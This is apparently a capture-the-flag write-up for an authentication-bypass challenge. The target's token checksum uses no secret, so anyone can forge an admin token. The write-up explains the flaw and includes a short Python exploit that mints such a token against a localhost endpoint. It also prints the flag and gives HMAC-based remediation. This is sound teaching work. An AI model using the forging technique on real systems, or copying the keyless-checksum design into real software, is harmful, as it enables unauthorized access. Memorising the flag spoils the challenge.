# Challenge 1 — Temporal Blindness

**Category:** Authentication Bypass / Logic Flaw
**Flag:** `CTF_CR1{T1M3ST4MP_1S_NOT_4_S1GN4TURE}`

## Target

```
POST /api/c1/request-token   {"username": "alice"}   -> token
POST /api/c1/admin-panel     {"token": "<token>"}     -> flag (admin only)
GET  /api/c1/reviewer-status                          -> server info
```

Token format: `username|unix_ts|seg0-seg1-seg2-seg3|checksum`

```python
def generate_review_token(username: str) -> str:
    ts = int(time.time())
    random.seed(ts)
    segments = [random.randint(0, 0xFFFF) for _ in range(4)]
    checksum  = (sum(segments) + ts) & 0xFF
    return f"{username}|{ts}|{'-'.join(f'{s:04x}' for s in segments)}|{checksum:02x}"

def validate_token(token: str, expected_user: str) -> bool:
    ...
    expected_chk = (sum(segs) + ts) & 0xFF
    if int(chk_str, 16) != expected_chk:
        return False
    return True
```

## 1. The vulnerability

Missing authentication: the value that's supposed to act as proof-of-origin
(the checksum) is computed entirely from fields the client already controls
(`ts` and the four segments). There is no value in the token that the
attacker cannot compute themselves.

## 2. Why the code fails

The developer's claim was: *"the token contains a timestamp, random values,
and a checksum — seeded with the current time, nobody can forge it."* The
implicit assumption is that `segments` could only have been produced by the
server's own `random.seed(ts)` call, so checking the checksum implicitly
checks "was this run through our PRNG."

But `validate_token()` never re-derives `segments` from its own PRNG to
compare against what was sent — it only checks that
`checksum == (sum(segs) + ts) & 0xFF`. That's an equation with no secret
input. Given *any* `ts` and *any* four segments, anyone can compute a valid
checksum with the same formula. The freshness check (`|now - ts| <= 60`)
makes the token *look* time-bound and secure, but does nothing to stop
forgery — the attacker simply uses the current timestamp.

In short: the design checks **integrity of a self-consistent tuple**, not
**authenticity of origin**. Those are different properties, and only the
second one matters for an auth token.

## 3. Impact

Complete authentication bypass with no prior token, no credentials, and no
knowledge of any secret. Anyone can mint a token for `username="admin"` and
gain admin-panel access.

## 4. Exploit

```python
import time, requests

ts = int(time.time())
segs = [0, 0, 0, 0]                       # arbitrary — client controls these
checksum = (sum(segs) + ts) & 0xFF        # publicly computable
token = f"admin|{ts}|{'-'.join(f'{s:04x}' for s in segs)}|{checksum:02x}"

r = requests.post("http://localhost:5001/api/c1/admin-panel", json={"token": token})
print(r.json())   # {'flag': 'CTF_CR1{...}', 'status': 'ACCESS GRANTED', ...}
```

Full script: [`../exploits/c1_exploit.py`](../exploits/c1_exploit.py)

## 5. Remediation

Replace the checksum with a real MAC, keyed by a secret the client never
sees and cannot derive:

```python
mac = hmac.new(SERVER_SECRET_KEY, f"{username}|{ts}".encode(),
                hashlib.sha256).hexdigest()
token = f"{username}|{ts}|{mac}"
```

Validate with `hmac.compare_digest`, keep the freshness window as
defense-in-depth (not as the primary control), and never rely on
"looks random" (PRNG output, checksums) as a substitute for a
cryptographic signature.
